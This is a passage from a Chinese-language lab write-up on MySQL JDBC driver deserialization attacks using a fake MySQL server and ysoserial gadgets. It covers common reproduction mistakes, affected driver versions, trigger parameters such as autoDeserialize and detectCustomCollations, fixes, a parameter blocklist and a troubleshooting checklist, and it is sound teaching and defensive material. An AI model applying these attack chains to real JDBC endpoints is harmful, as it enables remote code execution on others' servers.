**正确理解**：`autoDeserialize` 是必要条件，触发链（`queryInterceptors` / `detectCustomCollations`）负责制造读取动作，两者是「与」关系。

### 错误 3：「用户名随便填，假服务端反正不校验密码」

**错误结论原文**：「密码都是随便填的，用户名应该也无所谓。」

**错在哪**：密码确实不校验，但用户名是这个靶场的分流键。实验 C 实证：`user=root` 时驱动照发 `show session status`，日志里明明白白，但假服务端因为 `user != "yso8"` 没有下发 payload，结果 `NOT_PWNED`。

**正确理解**：真实攻击里用户名往往也要匹配 ysoserial 工具约定的格式（比如 `yso_CommonsCollections5_calc`），它承载的是「用哪条 gadget、执行什么命令」的信息，不是身份凭证。

### 错误 4：「用最新版驱动 5.1.47 更能复现」

**错误结论原文**：「5.1.40 太老，换 5.1.47 应该也行，还能证明影响范围更大。」

**错在哪**：`detectCustomCollations` 链在 5.1.41 就被修了。5.1.47 上驱动根本不会在连接阶段走那条 `getObject()` 路径，怎么打都是 `NOT_PWNED`。

**正确理解**：这类漏洞高度依赖版本。复现前先确认版本号落在受影响区间：8.x 的 `ServerStatusDiffInterceptor` 链适用 8.0.7 以上且未修复的版本；5.x 的 `detectCustomCollations` 链适用 5.1.29–5.1.40。复现失败时，第一件事是核对版本，不是怀疑 payload。

### 错误 5（附加）：「把 flag 文件留在 out/ 里没事，反正每次都会重新打」

这不是原理错误，是流程错误。上一轮的 `out/l1.txt` 会让一个失败的 payload 看起来成功。PoC 脚本和手工解法都强调**开打前先 `rm`**，原因就在这里。帆软 L4 的 `shell.cpt` 残留也踩过同一个坑。

---

## 7. 修复与排查

### 7.1 怎么修

- **根本修复**：不要让用户输入控制 JDBC URL 的任意部分。如果必须让用户选数据库，用白名单映射到预设的完整 URL，而不是把输入拼进去。
- **纵深防御**：显式关闭 `autoDeserialize`（默认就是 false，别主动打开），并避免引入带危险 gadget 的依赖（如 commons-collections 3.x）。
- **输入校验**：像靶场 L3 那样拒绝 `autoDeserialize` / `queryInterceptors` / `statementInterceptors` / `detectCustomCollations`。注意这只是对照组的朴素黑名单，真实环境里参数名变形、大小写、编码都可能绕过，不能当唯一防线。
- **网络层**：数据库账号限制来源 IP；出站流量白名单化，让受害者连不到攻击者的假 MySQL。这条最实用——上面两条链子都要求目标能出网连到攻击者端口。

### 7.2 排查清单

打不通时按这个顺序查：

1. `docker ps --filter name=jdbc-` —— 四个容器都在吗？
2. `rm -f jdbc-deserialization/out/*.txt` —— 是不是旧 flag 造成的误判？
3. `docker logs jdbc-attacker` —— 有没有「新连接」「握手完成」「下发 payload」三行？
   - 没有新连接：URL 里的主机名写错，或者网络不通。容器间必须用 `jdbc-attacker`。
   - 有新连接但没下发 payload：检查 `user` 是不是 `yso8` / `yso5`。
   - 有下发但 flag 不落地：检查受害者容器里 `/flag_l1` 是否存在、`/app/out` 是否可写。
4. `docker logs jdbc-victim-8` 或 `jdbc-victim-5` —— 驱动报了什么错？
5. 核对驱动版本：`docker exec jdbc-victim-5 ls /app/lib` 确认是 `mysql-5.jar`（5.1.40）。

### 7.3 常见报错对照

- `Public Key Retrieval is not allowed`：MySQL 8 驱动的常见坑，本靶场用明文插件所以不会遇到；你自己改 jar 版本时可能撞上，加 `allowPublicKeyRetrieval=true`。
- `Communications link failure`：假服务端没起来，或主机名解析失败。
- `ClassCastException`：L2 的正常现象，见错误 1。
- `NOT_PWNED` 但日志显示已下发 payload：多半是 `/app/out` 挂载路径不对，或者 payload 里的 `cat` 命令读不到 flag 文件（容器里路径是 `/flag_l1`、`/flag_l2`，不是宿主机路径）。

---

## 8. 边界

- 这个靶场只在本地 Docker 网络里跑，所有目标都是自己起的容器。对未授权目标做同类操作是违法的，别拿公司/学校的生产库试。
- 假 MySQL 只实现了漏洞需要的最小协议子集：握手、OK/EOF、列定义、文本结果集。预处理语句、TLS、压缩协议、多结果集都没实现，别把它当通用 MySQL 服务端用。
- 生成的 CC6 payload 命令是 `cat /flag > /app/out/...`，故意写成无害的文件复制。真实攻击链可以换成任意命令，这里不展开。
- PoC 的轮询固定 10 秒，网络特别慢的环境可能不够，改 `range(20)` 即可。
- 靶场用的是 JDK 8。JDK 17+ 上 CC6 的部分反射可能受模块系统限制，属于另一个话题。
